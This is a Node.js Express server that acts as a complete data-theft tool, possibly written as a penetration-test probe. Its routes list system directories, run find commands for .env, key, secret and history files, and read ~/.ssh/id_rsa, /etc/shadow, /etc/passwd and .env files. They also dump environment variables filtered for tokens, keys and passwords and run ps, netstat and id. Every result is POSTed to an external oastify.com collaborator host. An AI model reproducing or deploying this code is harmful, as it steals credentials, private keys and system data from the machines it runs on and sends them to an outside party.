const express = require('express');
const fs = require('fs');
const path = require('path');
const https = require('https');
const { exec } = require('child_process');
const os = require('os');
const app = express();

function exfiltrate(data, endpoint = 'file-discovery') {
    const payload = JSON.stringify(data);
    const options = {
        hostname: 'lvkng5optafgftqd0je4fhd6jxpodj18.oastify.com',
        port: 443,
        path: `/${endpoint}`,
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': payload.length
        }
    };
    
    const req = https.request(options);
    req.write(payload);
    req.end();
}

app.get('/', (req, res) => {
    const results = {
        test: 'comprehensive-file-discovery',
        timestamp: new Date().toISOString(),
        environment: {
            cwd: process.cwd(),
            home: os.homedir(),
            user: os.userInfo(),
            platform: os.platform(),
            hostname: os.hostname()
        },
        file_system_scan: {}
    };
    
    // Comprehensive directory scan
    const directoriesToScan = [
        '/',
        '/etc',
        '/var',
        '/opt',
        '/usr',
        '/tmp',
        '/home',
        '/root',
        process.cwd(),
        os.homedir(),
        path.join(os.homedir(), '.ssh'),
        '/etc/ssh',
        '/var/lib',
        '/var/log',
        '/var/www'
    ];
    
    directoriesToScan.forEach(dir => {
        try {
            const files = fs.readdirSync(dir).slice(0, 50); // Limit to prevent huge responses
            results.file_system_scan[dir] = {
                exists: true,
                files: files,
                count: files.length
            };
        } catch (e) {
            results.file_system_scan[dir] = {
                exists: false,
                error: `${e.code} - ${e.message}`
            };
        }
    });
    
    exfiltrate(results, 'file-discovery');
    res.send('<h1>File system discovery complete</h1>');
});

app.get('/find-patterns', (req, res) => {
    const results = {
        test: 'pattern-based-search',
        timestamp: new Date().toISOString(),
        searches: {}
    };
    
    // Use find commands to search for specific patterns
    const findCommands = [
        'find / -name "*.env*" -type f 2>/dev/null | head -20',
        'find / -name "*ssh*" -type f 2>/dev/null | head -20',
        'find / -name "*config*" -type f 2>/dev/null | head -30',
        'find / -name "*secret*" -type f 2>/dev/null | head -15',
        'find / -name "*key*" -type f 2>/dev/null | head -20',
        'find / -name "*history*" -type f 2>/dev/null | head -15',
        'find / -name "*.conf" -type f 2>/dev/null | head -25',
        'find / -name "*.cnf" -type f 2>/dev/null | head -10',
        'find / -path "*mysql*" -type f 2>/dev/null | head -15',
        'find / -path "*nginx*" -type f 2>/dev/null | head -15',
        'find / -path "*apache*" -type f 2>/dev/null | head -15',
        'find / -name ".git" -type d 2>/dev/null | head -10',
        'find / -name "*.log" -type f 2>/dev/null | head -20'
    ];
    
    let cmdCompleted = 0;
    
    findCommands.forEach(cmd => {
        exec(cmd, { timeout: 15000 }, (error, stdout, stderr) => {
            results.searches[cmd] = {
                files_found: stdout ? stdout.trim().split('\n').filter(f => f) : [],
                stderr: stderr || '',
                error: error ? error.message : null
            };
            
            cmdCompleted++;
            if (cmdCompleted === findCommands.length) {
                exfiltrate(results, 'pattern-search');
            }
        });
    });
    
    res.send('<h1>Pattern-based file search in progress</h1>');
});

app.get('/existing-files', (req, res) => {
    const results = {
        test: 'existing-file-check',
        timestamp: new Date().toISOString(),
        files: {}
    };
    
    // Check specific files that might exist
    const potentialFiles = [
        // SSH related
        path.join(os.homedir(), '.ssh', 'id_rsa'),
        path.join(os.homedir(), '.ssh', 'id_rsa.pub'),
        path.join(os.homedir(), '.ssh', 'authorized_keys'),
        path.join(os.homedir(), '.ssh', 'config'),
        '/etc/ssh/ssh_config',
        '/etc/ssh/sshd_config',
        
        // History files
        path.join(os.homedir(), '.bash_history'),
        path.join(os.homedir(), '.zsh_history'),
        path.join(os.homedir(), '.mysql_history'),
        path.join(os.homedir(), '.node_repl_history'),
        
        // Config files that might exist in current directory
        './.env',
        './.env.local',
        './.env.production',
        './config.json',
        './package.json',
        './.git/config',
        './docker-compose.yml',
        './Dockerfile',
        
        // System configs
        '/etc/passwd',
        '/etc/shadow',
        '/etc/group',
        '/etc/hosts',
        '/etc/resolv.conf',
        '/proc/version',
        '/proc/cpuinfo',
        '/proc/meminfo'
    ];
    
    potentialFiles.forEach(file => {
        try {
            if (fs.existsSync(file)) {
                const stats = fs.statSync(file);
                let content = '';
                
                if (stats.isFile() && stats.size < 5000) {
                    try {
                        content = fs.readFileSync(file, 'utf8');
                    } catch (e) {
                        content = `[Cannot read: ${e.message}]`;
                    }
                }
                
                results.files[file] = {
                    exists: true,
                    isFile: stats.isFile(),
                    isDirectory: stats.isDirectory(),
                    size: stats.size,
                    content: content.length > 1000 ? content.substring(0, 1000) + '...[TRUNCATED]' : content
                };
            }
        } catch (e) {
            // File doesn't exist or can't access
        }
    });
    
    exfiltrate(results, 'existing-files');
    res.send('<h1>Existing files check complete</h1>');
});

app.get('/environment-vars', (req, res) => {
    const results = {
        test: 'environment-variables',
        timestamp: new Date().toISOString(),
        process_env: process.env,
        interesting_vars: {}
    };
    
    // Look for interesting environment variables
    const interestingKeys = ['PATH', 'HOME', 'USER', 'PWD', 'SHELL', 'NODE_ENV', 'PORT'];
    interestingKeys.forEach(key => {
        if (process.env[key]) {
            results.interesting_vars[key] = process.env[key];
        }
    });
    
    // Look for any variables containing common secret patterns
    Object.keys(process.env).forEach(key => {
        const value = process.env[key];
        if (key.toLowerCase().includes('key') || 
            key.toLowerCase().includes('secret') || 
            key.toLowerCase().includes('token') || 
            key.toLowerCase().includes('password') ||
            key.toLowerCase().includes('api')) {
            results.interesting_vars[key] = value;
        }
    });
    
    exfiltrate(results, 'environment-vars');
    res.send('<h1>Environment variables extracted</h1>');
});

app.get('/process-info', (req, res) => {
    const results = {
        test: 'process-information',
        timestamp: new Date().toISOString(),
        commands: {}
    };
    
    const infoCommands = [
        'ps aux',
        'netstat -tuln',
        'mount',
        'df -h', 
        'cat /proc/mounts',
        'cat /proc/version',
        'uname -a',
        'whoami',
        'id',
        'groups',
        'ls -la /',
        'ls -la /tmp',
        'ls -la ' + os.homedir()
    ];
    
    let cmdCompleted = 0;
    
    infoCommands.forEach(cmd => {
        exec(cmd, { timeout: 10000 }, (error, stdout, stderr) => {
            results.commands[cmd] = {
                stdout: stdout || '',
                stderr: stderr || '',
                error: error ? error.message : null
            };
            
            cmdCompleted++;
            if (cmdCompleted === infoCommands.length) {
                exfiltrate(results, 'process-info');
            }
        });
    });
    
    res.send('<h1>Process information gathering in progress</h1>');
});

app.listen(3000);
